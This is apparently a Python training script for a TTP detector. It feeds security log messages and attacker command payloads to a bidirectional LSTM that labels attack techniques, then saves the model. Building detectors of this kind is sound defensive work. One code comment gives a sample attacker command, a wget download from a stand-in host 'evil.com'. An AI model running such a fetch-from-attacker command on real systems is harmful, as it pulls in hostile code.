import pandas as pd
import numpy as np
import joblib
import pickle
import os

# TensorFlow / Keras (Deep Learning)
from tensorflow.keras.models import Sequential
from tensorflow.keras.layers import Dense, LSTM, Embedding, SpatialDropout1D, Bidirectional
from tensorflow.keras.preprocessing.text import Tokenizer
from tensorflow.keras.preprocessing.sequence import pad_sequences
from tensorflow.keras.utils import to_categorical
from tensorflow.keras.callbacks import EarlyStopping

# Sklearn (Data Splitting & Metrics)
from sklearn.model_selection import train_test_split
from sklearn.preprocessing import LabelEncoder
from sklearn.metrics import classification_report, confusion_matrix

# --- CONFIGURATION ---
# We assume the cleaning script 'clean_logs.py' was run and created this file:
DATA_FILE = 'unified_ttp_dataset.csv' 
MODEL_FILE = 'ttp_lstm_model.h5'
TOKENIZER_FILE = 'ttp_tokenizer.pkl'
ENCODER_FILE = 'ttp_encoder.pkl'

# Hyperparameters (Tuned for Log Data)
MAX_NB_WORDS = 5000       # Vocabulary size (top 5000 most common words)
MAX_SEQUENCE_LENGTH = 100 # Maximum length of a log line
EMBEDDING_DIM = 128       # Vector size representing each word

def train_ttp_model():
    print("🕵️  INITIALIZING TTP DETECTIVE (LSTM)...")
    
    # 1. Load Data
    if not os.path.exists(DATA_FILE):
        print(f"❌ Error: {DATA_FILE} not found. Please run 'clean_logs.py' first!")
        return

    df = pd.read_csv(DATA_FILE)
    df.fillna('', inplace=True)
    
    # Filter out 'Benign/Other' to focus on ATTACK classes (optional, but recommended)
    # df = df[df['ttp_label'] != 'Benign/Other'] 
    
    print(f"   - Loaded {len(df)} security events.")
    print(f"   - Classes found: {df['ttp_label'].unique()}")

    # 2. Text Engineering
    # We combine the "message" (system log) and "payload" (hacker command)
    # This gives the LSTM the full context: "CMD: wget http://evil.com"
    df['feature_text'] = df['message'].astype(str) + " " + df['payload'].astype(str)
    
    X_text = df['feature_text'].values
    y_labels = df['ttp_label'].values

    # 3. Tokenization (Turning Text -> Numbers)
    print("   - Tokenizing logs and commands...")
    # filters: remove punctuation so 'wget' and 'wget;' are treated the same
    tokenizer = Tokenizer(num_words=MAX_NB_WORDS, filters='!"#$%&()*+,-./:;<=>?@[\\]^_`{|}~\t\n', lower=True)
    tokenizer.fit_on_texts(X_text)
    
    # Convert text to sequences of integers
    X = tokenizer.texts_to_sequences(X_text)
    # Pad sequences so they are all the same length (required for LSTM)
    X = pad_sequences(X, maxlen=MAX_SEQUENCE_LENGTH)
    
    print(f"   - Vocabulary size: {len(tokenizer.word_index)}")

    # 4. Label Encoding (Target -> One-Hot Vectors)
    encoder = LabelEncoder()
    y_int = encoder.fit_transform(y_labels)
    y = to_categorical(y_int) # e.g. [0, 0, 1, 0]
    
    # 5. Split Data (80% Train, 20% Test)
    X_train, X_test, y_train, y_test = train_test_split(X, y, test_size=0.2, random_state=42)
    
    # 6. Build LSTM Architecture
    print("🧠 BUILDING NEURAL NETWORK...")
    model = Sequential()
    
    # Layer 1: Embedding
    # Turns integers into dense vectors. Learns that 'wget' is similar to 'curl'.
    model.add(Embedding(MAX_NB_WORDS, EMBEDDING_DIM, input_length=X.shape[1]))
    
    # Layer 2: Spatial Dropout
    # Prevents overfitting by dropping entire 1D feature maps
    model.add(SpatialDropout1D(0.2))
    
    # Layer 3: Bidirectional LSTM
    # The core logic. Reads text Forward AND Backward to understand context.
    model.add(Bidirectional(LSTM(100, dropout=0.2, recurrent_dropout=0.0))) 
    
    # Layer 4: Output
    # Softmax layer to output probabilities for each TTP class
    model.add(Dense(y.shape[1], activation='softmax'))
    
    model.compile(loss='categorical_crossentropy', optimizer='adam', metrics=['accuracy'])
    print(model.summary())
    
    # 7. Train
    print("🔥 TRAINING STARTED...")
    # Stop training if validation loss doesn't improve for 3 epochs
    early_stop = EarlyStopping(monitor='val_loss', patience=3, restore_best_weights=True)
    
    history = model.fit(X_train, y_train, 
                        epochs=10, 
                        batch_size=64, 
                        validation_split=0.1,
                        callbacks=[early_stop])
    
    # 8. Evaluation
    print("\n✅ EVALUATION ON TEST SET:")
    accr = model.evaluate(X_test, y_test)
    print(f'   Accuracy: {accr[1]*100:.2f}%')
    
    # Detailed Report
    y_pred = model.predict(X_test)
    y_pred_classes = np.argmax(y_pred, axis=1)
    y_test_classes = np.argmax(y_test, axis=1)
    
    print("\nCLASSIFICATION REPORT:")
    print(classification_report(y_test_classes, y_pred_classes, target_names=encoder.classes_))

    # 9. Save Everything for Deployment
    print("💾 Saving models...")
    model.save(MODEL_FILE)
    with open(TOKENIZER_FILE, 'wb') as f:
        pickle.dump(tokenizer, f)
    with open(ENCODER_FILE, 'wb') as f:
        pickle.dump(encoder, f)
        
    print(f"📦 System Ready. Model saved to {MODEL_FILE}")

if __name__ == '__main__':
    train_ttp_model()